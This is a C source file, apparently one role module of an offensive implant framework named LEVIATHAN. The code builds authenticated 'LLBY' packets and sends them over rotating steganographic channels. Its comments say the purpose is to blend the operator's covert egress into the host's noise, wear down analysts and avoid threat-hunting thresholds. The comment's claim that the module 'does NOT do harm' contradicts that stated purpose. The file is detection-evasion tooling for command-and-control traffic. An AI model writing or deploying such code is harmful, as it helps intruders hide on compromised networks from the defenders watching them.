/*
 * LEVIATHAN — LULLABY (Tier 13, Special)
 * Psychological subversion orchestrator. Sends crafted benign-looking
 * packets across every stego channel so the operator's egress blends
 * with the host's natural noise floor — fatiguing analysts and tripping
 * hunting thresholds less.
 *
 * Lullaby does NOT do harm. It sanitizes the operator's own egress
 * pattern. Pinch of SHA3 over the LLBY header so peers can authenticate
 * the traffic as ours.
 */

#include "../include/roles.h"

static u8 g_lullaby_seed;

void lv_role_lullaby(void) {
    u8 buf[64];
    u32 p = 0;
    *(u32 *)(buf + p) = 0x4C4C4259;       /* "LLBY" */
    p += 4;
    *(u32 *)(buf + p) = g_state.node_id;
    p += 4;
    g_lullaby_seed ^= (u8)__rdtsc();
    buf[p++] = g_lullaby_seed;

    u8 hash[SHA3_512_BYTES];
    sha3_512(buf, p, hash);
    if (sizeof(buf) - p >= 16) {
        memcpy(buf + p, hash, 16);
        p += 16;
    }

    int chan = (int)((GetTickCount64() / 60000) % 6);
    lv_stego_send(buf, p, chan);
}
